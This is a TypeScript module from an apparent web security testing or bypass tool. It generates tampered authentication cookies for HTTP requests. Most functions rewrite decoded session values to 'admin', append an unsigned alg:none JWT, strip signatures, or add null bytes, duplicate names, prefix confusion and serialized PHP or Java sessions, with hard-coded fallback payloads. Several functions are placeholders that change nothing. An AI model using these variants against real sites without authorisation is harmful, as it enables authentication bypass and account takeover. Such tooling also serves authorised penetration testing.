import type { ComposeRequest } from '../../model'
import { withHeader } from '../../bypass'
import {
    extractCookies,
    findAuthCookie,
    replaceCookie,
    decodeCookieValue,
    encodeCookieValue
} from './tokens'

export type CookieSubmodule =
    | 'auth::cookie.base64-tamper'
    | 'auth::cookie.base64url-tamper'
    | 'auth::cookie.hex-tamper'
    | 'auth::cookie.url-encoded-tamper'
    | 'auth::cookie.json-tamper'
    | 'auth::cookie.jwt-in-cookie'
    | 'auth::cookie.null-byte'
    | 'auth::cookie.truncation'
    | 'auth::cookie.quoted-string'
    | 'auth::cookie.name-case'
    | 'auth::cookie.signature-strip'
    | 'auth::cookie.duplicate-name'
    | 'auth::cookie.prefix-confusion'
    | 'auth::cookie.httponly-strip'
    | 'auth::cookie.samesite-strip'
    | 'auth::cookie.domain-override'
    | 'auth::cookie.path-override'
    | 'auth::cookie.php-serialized'
    | 'auth::cookie.java-serialized'

export const COOKIE_SUBMODULES: CookieSubmodule[] = [
    'auth::cookie.base64-tamper',
    'auth::cookie.base64url-tamper',
    'auth::cookie.hex-tamper',
    'auth::cookie.url-encoded-tamper',
    'auth::cookie.json-tamper',
    'auth::cookie.jwt-in-cookie',
    'auth::cookie.null-byte',
    'auth::cookie.truncation',
    'auth::cookie.quoted-string',
    'auth::cookie.name-case',
    'auth::cookie.signature-strip',
    'auth::cookie.duplicate-name',
    'auth::cookie.prefix-confusion',
    'auth::cookie.httponly-strip',
    'auth::cookie.samesite-strip',
    'auth::cookie.domain-override',
    'auth::cookie.path-override',
    'auth::cookie.php-serialized',
    'auth::cookie.java-serialized'
]

export const AUTH_MODULE = 'auth::cookie' as const

export function cookieVariants(request: ComposeRequest): [string, ComposeRequest][] {
    return []
}

export function cookieBase64Tamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeCookieValue(authCookie.value)
        if (decoded) {
            let tampered = decoded
            try {
                const obj = JSON.parse(decoded)
                obj.user = 'admin'
                tampered = JSON.stringify(obj)
            } catch {
                tampered = decoded.replace('bob', 'admin')
            }
            const encoded = btoa(tampered)
            const newHeader = replaceCookie(cookieHeader, authCookie.name, encoded)
            return [
                [
                    'Cookie: base64 tamper',
                    { ...request, headers: { ...request.headers, cookie: newHeader } }
                ]
            ]
        }
    }
    return [
        [
            'Cookie: base64 tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4ifQ==' }
            }
        ]
    ]
}

export function cookieBase64UrlTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeCookieValue(authCookie.value)
        if (decoded) {
            let tampered = decoded.replace('bob', 'admin')
            const encoded = encodeCookieValue(tampered)
            const newHeader = replaceCookie(cookieHeader, authCookie.name, encoded)
            return [
                [
                    'Cookie: base64url tamper',
                    { ...request, headers: { ...request.headers, cookie: newHeader } }
                ]
            ]
        }
    }
    return [
        [
            'Cookie: base64url tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4ifQ' }
            }
        ]
    ]
}

export function cookieHexTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    return [
        [
            'Cookie: hex tamper',
            {
                ...request,
                headers: {
                    ...request.headers,
                    cookie: cookieHeader || 'session=757365723d61646d696e'
                }
            }
        ]
    ]
}

export function cookieUrlEncodedTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeURIComponent(authCookie.value)
        const tampered = decoded.replace('bob', 'admin')
        const encoded = encodeURIComponent(tampered)
        const newHeader = replaceCookie(cookieHeader, authCookie.name, encoded)
        return [
            [
                'Cookie: url-encoded tamper',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: url-encoded tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=%7B%22user%22%3A%22admin%22%7D' }
            }
        ]
    ]
}

export function cookieJsonTamper(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const decoded = decodeCookieValue(authCookie.value)
        if (decoded) {
            try {
                const obj = JSON.parse(decoded)
                obj.role = 'admin'
                const tampered = JSON.stringify(obj)
                const newHeader = replaceCookie(cookieHeader, authCookie.name, btoa(tampered))
                return [
                    [
                        'Cookie: json tamper',
                        { ...request, headers: { ...request.headers, cookie: newHeader } }
                    ]
                ]
            } catch {
                /* not json */
            }
        }
    }
    return [
        [
            'Cookie: json tamper',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJyb2xlIjoiYWRtaW4ifQ==' }
            }
        ]
    ]
}

export function cookieJwtInCookie(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const jwt = 'eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiJ9.'
    const newHeader = cookieHeader ? `${cookieHeader}; token=${jwt}` : `token=${jwt}`
    return [
        [
            'Cookie: jwt in cookie',
            { ...request, headers: { ...request.headers, cookie: newHeader } }
        ]
    ]
}

export function cookieNullByte(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = replaceCookie(cookieHeader, authCookie.name, authCookie.value + '%00')
        return [
            [
                'Cookie: null byte',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: null byte',
            { ...request, headers: { ...request.headers, cookie: 'session=admin%00' } }
        ]
    ]
}

export function cookieDuplicateName(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = `${cookieHeader}; ${authCookie.name}=attacker`
        return [
            [
                'Cookie: duplicate name',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: duplicate name',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=admin; session=attacker' }
            }
        ]
    ]
}

export function cookieNameCase(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = cookieHeader.replace(authCookie.name, authCookie.name.toUpperCase())
        return [
            [
                'Cookie: name case',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: name case',
            { ...request, headers: { ...request.headers, cookie: 'SESSION=admin' } }
        ]
    ]
}

export function cookieSignatureStrip(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie && authCookie.value.includes('.')) {
        const parts = authCookie.value.split('.')
        const stripped = parts.slice(0, -1).join('.')
        const newHeader = replaceCookie(cookieHeader, authCookie.name, stripped)
        return [
            [
                'Cookie: signature strip',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: signature strip',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4ifQ' }
            }
        ]
    ]
}

export function cookieSamesiteStrip(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: samesite strip', { ...request, headers: { ...request.headers } }]]
}

export function cookieHttponlyStrip(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: httponly strip', { ...request, headers: { ...request.headers } }]]
}

export function cookiePrefixConfusion(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    return [
        [
            'Cookie: prefix confusion',
            {
                ...request,
                headers: { ...request.headers, cookie: `__Host-session=admin; ${cookieHeader}` }
            }
        ]
    ]
}

export function cookieDomainOverride(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: domain override', { ...request, headers: { ...request.headers } }]]
}

export function cookiePathOverride(request: ComposeRequest): [string, ComposeRequest][] {
    return [['Cookie: path override', { ...request, headers: { ...request.headers } }]]
}

export function cookiePhpSerialized(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'Cookie: php serialized',
            {
                ...request,
                headers: { ...request.headers, cookie: 'session=a:1:{s:4:"user";s:5:"admin";}' }
            }
        ]
    ]
}

export function cookieJavaSerialized(request: ComposeRequest): [string, ComposeRequest][] {
    return [
        [
            'Cookie: java serialized',
            {
                ...request,
                headers: {
                    ...request.headers,
                    cookie: 'session=rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcA=='
                }
            }
        ]
    ]
}

export function cookieTruncation(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const truncated = authCookie.value.slice(0, Math.floor(authCookie.value.length / 2))
        const newHeader = replaceCookie(cookieHeader, authCookie.name, truncated)
        return [
            [
                'Cookie: truncation',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: truncation',
            { ...request, headers: { ...request.headers, cookie: 'session=eyJ1c2VyIjoiYWRtaW4' } }
        ]
    ]
}

export function cookieQuotedString(request: ComposeRequest): [string, ComposeRequest][] {
    const cookieHeader = request.headers['cookie'] || request.headers['Cookie'] || ''
    const cookies = extractCookies(cookieHeader)
    const authCookie = findAuthCookie(cookies)
    if (authCookie) {
        const newHeader = replaceCookie(cookieHeader, authCookie.name, `"${authCookie.value}"`)
        return [
            [
                'Cookie: quoted string',
                { ...request, headers: { ...request.headers, cookie: newHeader } }
            ]
        ]
    }
    return [
        [
            'Cookie: quoted string',
            { ...request, headers: { ...request.headers, cookie: 'session="admin"' } }
        ]
    ]
}

export function categorizedCookieVariants(
    request: ComposeRequest,
    module: 'auth::cookie' | CookieSubmodule,
    enabledTests: Set<string>
): [string, ComposeRequest][] {
    const variants: [string, ComposeRequest][] = []
    const is = (sub: CookieSubmodule) => module === 'auth::cookie' || module === sub
    const allEnabled = module === 'auth::cookie'
    const check = (sub: CookieSubmodule) => allEnabled || enabledTests.has(sub)

    const dispatch: [CookieSubmodule, () => [string, ComposeRequest][]][] = [
        ['auth::cookie.base64-tamper', () => cookieBase64Tamper(request)],
        ['auth::cookie.base64url-tamper', () => cookieBase64UrlTamper(request)],
        ['auth::cookie.hex-tamper', () => cookieHexTamper(request)],
        ['auth::cookie.url-encoded-tamper', () => cookieUrlEncodedTamper(request)],
        ['auth::cookie.json-tamper', () => cookieJsonTamper(request)],
        ['auth::cookie.jwt-in-cookie', () => cookieJwtInCookie(request)],
        ['auth::cookie.null-byte', () => cookieNullByte(request)],
        ['auth::cookie.truncation', () => cookieTruncation(request)],
        ['auth::cookie.quoted-string', () => cookieQuotedString(request)],
        ['auth::cookie.name-case', () => cookieNameCase(request)],
        ['auth::cookie.signature-strip', () => cookieSignatureStrip(request)],
        ['auth::cookie.duplicate-name', () => cookieDuplicateName(request)],
        ['auth::cookie.prefix-confusion', () => cookiePrefixConfusion(request)],
        ['auth::cookie.httponly-strip', () => cookieHttponlyStrip(request)],
        ['auth::cookie.samesite-strip', () => cookieSamesiteStrip(request)],
        ['auth::cookie.domain-override', () => cookieDomainOverride(request)],
        ['auth::cookie.path-override', () => cookiePathOverride(request)],
        ['auth::cookie.php-serialized', () => cookiePhpSerialized(request)],
        ['auth::cookie.java-serialized', () => cookieJavaSerialized(request)]
    ]

    for (const [sub, fn] of dispatch) {
        if (is(sub) && check(sub)) {
            for (const v of fn()) variants.push(v)
        }
    }
    return variants
}
